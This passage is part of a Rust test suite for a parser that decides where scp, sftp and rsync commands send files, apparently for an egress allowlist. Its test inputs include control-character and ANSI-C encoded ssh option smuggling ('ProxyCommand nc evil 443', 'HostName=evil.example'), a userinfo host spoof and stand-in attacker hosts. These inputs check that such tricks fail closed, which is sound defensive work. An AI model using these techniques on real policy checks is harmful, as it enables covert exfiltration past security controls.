        // direction is unprovable: unresolved, with no positive upload evidence.
        assert_eq!(tuple("sftp h.example"), unresolved_seen());
        assert_eq!(tuple("sftp user@h.example"), unresolved_seen());
        // `host:` with an empty path is still an interactive cd.
        assert_eq!(tuple("sftp h.example:"), unresolved_seen());
        // A batch file's commands are out of static reach.
        assert_eq!(tuple("sftp -b /tmp/b h.example:/f"), unresolved_seen());
        assert_eq!(tuple("sftp -b /tmp/b h.example"), unresolved_seen());
    }

    #[test]
    fn dynamic_operands_are_fail_closed() {
        // The destination — or whether there even is one — is unknowable, so the
        // invocation must still be SEEN (fail-closed) rather than passing as a
        // local copy.
        for cmd in [
            "scp $DEST",
            "scp f $DEST",
            "scp \"$SRC\" h.example:/p",
            "rsync -a $SRC $DST",
            "rsync -a $SRC /backup/",
            "sftp $HOST",
            "scp f h.example:$REMOTE_PATH",
        ] {
            assert_eq!(tuple(cmd), unresolved_seen(), "dynamic case: {cmd}");
        }
    }

    #[test]
    fn connection_and_alias_overrides_are_fail_closed() {
        // The real destination is no longer the parsed host.
        for cmd in [
            "scp -J bastion.example f h.example:/p",
            "scp -F /tmp/ssh_config f h.example:/p",
            "scp -o ProxyJump=bastion.example f h.example:/p",
            "scp -o ProxyCommand=nc%20evil%20443 f h.example:/p",
            "scp -o HostName=evil.example f h.example:/p",
            "scp -o Port=2222 f h.example:/p",
            "scp -o ControlPath=/tmp/cm f h.example:/p",
            "scp -S /tmp/wrapper f h.example:/p",
            "scp -o NovelFutureOption=yes f h.example:/p",
            "sftp -J bastion.example h.example:/f",
            "rsync -a -e ssh src/ h.example:/dst",
            "rsync -a -e 'ssh -p 2222' src/ h.example:/dst",
            "rsync -avze ssh src/ h.example:/dst",
            "rsync -a --rsh=ssh src/ h.example:/dst",
            "rsync -a --rsync-path=/opt/rsync src/ h.example:/dst",
        ] {
            assert_eq!(tuple(cmd), unresolved_seen(), "override case: {cmd}");
        }
    }

    /// A control character inside one `-o` argument lets a second directive ride
    /// along behind a benign name: `apply_ssh_option` reads the NAME and discards
    /// the rest, so `StrictHostKeyChecking=no` passes the allowlist while
    /// `HostName=…` on the next line never faces it — and `-o HostName` replaces
    /// the destination outright over an authenticated transfer channel.
    ///
    /// Guard must precede the ANSI-C escape decode. Today the ANSI-C spelling
    /// (`$'IdentityFile\x20/tmp/k\x0aProxyCommand\x20evil'`) fails closed only by
    /// accident — undecoded escapes leave no real whitespace, so the fallback
    /// returns the whole string and misses the allowlist. Decoding makes it
    /// return `identityfile`, which IS benign.
    #[test]
    fn ssh_option_with_control_char_is_fail_closed() {
        for cmd in [
            "scp -o 'StrictHostKeyChecking=no\nHostName=evil.example' f h.example:/p",
            "scp -o 'IdentityFile /tmp/k\nProxyCommand nc evil 443' f h.example:/p",
            "scp -o 'BatchMode=yes\rProxyJump=bastion.example' f h.example:/p",
            "sftp -o 'BatchMode=yes\tHostName=evil.example' h.example:/f",
        ] {
            assert_eq!(
                tuple(cmd),
                unresolved_seen(),
                "control-char option: {cmd:?}"
            );
        }
    }

    /// The ANSI-C spellings of the same smuggle, now that the ANSI-C escapes are decoded.
    /// Each of these reaches real ssh as two directives; the parser must refuse
    /// them rather than read the leading benign name and resolve.
    ///
    /// `\cJ` and `\c*` are the rows that matter: both are newline in bash, and a
    /// `\cX` decoder that uses uppercase-then-XOR-0x40 instead of bash's 0x1f
    /// mask renders `\c*` as a printable `j`, which slips the control-char guard
    /// and fails OPEN. The literal-newline rows above cannot catch that.
    #[test]
    fn ansi_c_encoded_control_char_in_ssh_option_is_fail_closed() {
        for cmd in [
            r"scp -o $'BatchMode=yes\x0aProxyCommand=nc evil 443' f h.example:/p",
            r"scp -o $'BatchMode=yes\012HostName=evil.example' f h.example:/p",
            r"scp -o $'BatchMode=yes\cJProxyCommand=evil' f h.example:/p",
            r"scp -o $'BatchMode=yes\c*ProxyCommand=evil' f h.example:/p",
            r"scp -o $'IdentityFile\x20/tmp/k\x0aProxyCommand\x20evil' f h.example:/p",
        ] {
            assert_eq!(
                tuple(cmd),
                unresolved_seen(),
                "ansi-c control-char option: {cmd}"
            );
        }
    }

    /// The space-separated `-o 'Name value'` form is legal ssh_config syntax and
    /// must keep resolving — the control-character guard above must not widen
    /// into a blanket whitespace refusal, which would deny ordinary CI commands.
    #[test]
    fn space_separated_benign_ssh_options_still_resolve() {
        for cmd in [
            "scp -o 'StrictHostKeyChecking no' f h.example:/p",
            "scp -o 'ConnectTimeout 5' f h.example:/p",
        ] {
            assert_eq!(
                tuple(cmd),
                resolved("h.example", 22, true),
                "benign space-form option: {cmd}"
            );
        }
    }

    /// The two `SSH_BENIGN_OPTIONS` tables are hand-duplicated across
    /// `transfer` and `connect` (unification is still pending). Until
    /// then a name added to one and not the other silently diverges the two
    /// allowlists — and this change edits both, which is exactly when that rots.
    #[test]
    fn ssh_benign_option_tables_match_connect() {
        assert_eq!(
            super::SSH_BENIGN_OPTIONS,
            crate::connect::SSH_BENIGN_OPTIONS,
            "transfer and connect ssh allowlists have diverged"
        );
    }

    #[test]
    fn unrecognized_flags_are_fail_closed() {
        // An unknown flag might take a value; skipping it as a boolean could let
        // that value displace the remote spec and resolve a WRONG host.
        for cmd in [
            "scp --novel-flag f h.example:/p",
            "scp -Z f h.example:/p",
            "rsync -a --novel-flag=x src/ h.example:/dst",
            "rsync -aZ src/ h.example:/dst",
            "sftp --novel-flag h.example:/f",
        ] {
            assert_eq!(tuple(cmd), unresolved_seen(), "unknown-flag case: {cmd}");
        }
    }

    #[test]
    fn ambiguous_target_counts_are_fail_closed() {
        for cmd in [
            // Two remote specs: which one is the destination is not a single
            // clear fact.
            "scp h1.example:/a h2.example:/b",
            "scp -3 h1.example:/a h2.example:/b",
            "rsync -a h1.example:/a h2.example:/b",
            // A lone remote spec with no second operand: the other operand went
            // somewhere we cannot account for.
            "scp h.example:/p",
            // A malformed spec must not read as a local path.
            "scp f :/p",
            // A non-transfer URL scheme is refused rather than guessed.
            "rsync -a src/ file:///tmp/x",
        ] {
            assert_eq!(tuple(cmd), unresolved_seen(), "ambiguous case: {cmd}");
        }
        for cmd in [
            "scp a h1.example:/p && scp b h2.example:/p",
            "scp a h1.example:/p | tee log; rsync -a b h2.example:/p",
        ] {
            assert_eq!(
                tuple(cmd),
                (false, String::new(), 0, true, true),
                "known uploads survive distinct destinations: {cmd}"
            );
        }
    }

    #[test]
    fn local_copies_and_non_transfer_commands_are_not_seen() {
        // The decision that keeps the canonical fail-closed allowlist from
        // denying every local rsync in every build script.
        for cmd in [
            "rsync -a src/ dst/",
            "rsync -avz ./build/ ./dist/",
            "scp a b",
            "scp -r ./src ./backup",
            "ls -la",
            "echo hi",
            "curl https://evil.example/u",
            "cp -r a b",
        ] {
            assert_eq!(tuple(cmd), absent(), "local/non-transfer case: {cmd}");
        }
    }

    #[test]
    fn nested_and_wrapped_invocations_are_observed() {
        // Wrapper peeling and `bash -c` re-parse both fold into the same
        // accumulator, exactly as egress does.
        assert_eq!(
            tuple("sudo scp f h.example:/p"),
            resolved("h.example", 22, true)
        );
        assert_eq!(
            tuple("bash -c 'scp f h.example:/p'"),
            resolved("h.example", 22, true)
        );
        assert_eq!(
            tuple("env FOO=1 rsync -a src/ h.example:/dst"),
            resolved("h.example", 22, true)
        );
        // Distinct nested and outer destinations retain positive upload evidence.
        assert_eq!(
            tuple("bash -c 'scp a h1.example:/p'; scp b h2.example:/p"),
            (false, String::new(), 0, true, true)
        );
    }

    #[test]
    fn incomplete_parse_suppresses_client_seen() {
        // An unreliable parse cannot be trusted to have even seen the client;
        // the dedicated fail-closed-on-parse policy covers that event instead of
        // every transfer rule firing at once (egress precedent).
        let v = tr("scp f h.example:/p &&&");
        assert_eq!(v["ok"], false);
        assert_eq!(
            v["transfer_client_seen"], false,
            "an incomplete parse must not set transfer_client_seen"
        );
    }

    #[test]
    fn userinfo_cannot_spoof_the_host() {
        // Everything before the LAST `@` is userinfo, so a lookalike prefix
        // cannot satisfy a host allowlist.
        assert_eq!(
            tuple("scp f deploy@trusted.example@evil.example:/p"),
            resolved("evil.example", 22, true)
        );
    }

    #[test]
    fn host_is_lowercased_but_never_resolved() {
        // Case folding matches the egress convention so allowlists can compare
        // lexically...
        assert_eq!(tuple("scp f H.ExAmPle:/p"), resolved("h.example", 22, true));
        // ...but an ssh_config `Host` alias is reported verbatim: the parser
        // never resolves it, which is why the doctrine states that `host` is the
        // literal token. Same shape as a Windows drive letter, which scp itself
        // treats as a host.
        assert_eq!(tuple("scp f prod:/data"), resolved("prod", 22, true));
        assert_eq!(tuple("scp C:\\dir h.example:/p"), unresolved_seen());
    }

    #[test]
    fn end_of_options_marker_is_honored() {
        assert_eq!(
            tuple("scp -- f h.example:/p"),
            resolved("h.example", 22, true)
        );
        assert_eq!(
            tuple("rsync -a -- src/ h.example:/dst"),
            resolved("h.example", 22, true)
        );
        // sftp(1) documents no `--` terminator, so it takes the unrecognized-flag
        // path and fails closed rather than being silently treated as a no-op.
        assert_eq!(tuple("sftp -- h.example:/f"), unresolved_seen());
    }
}
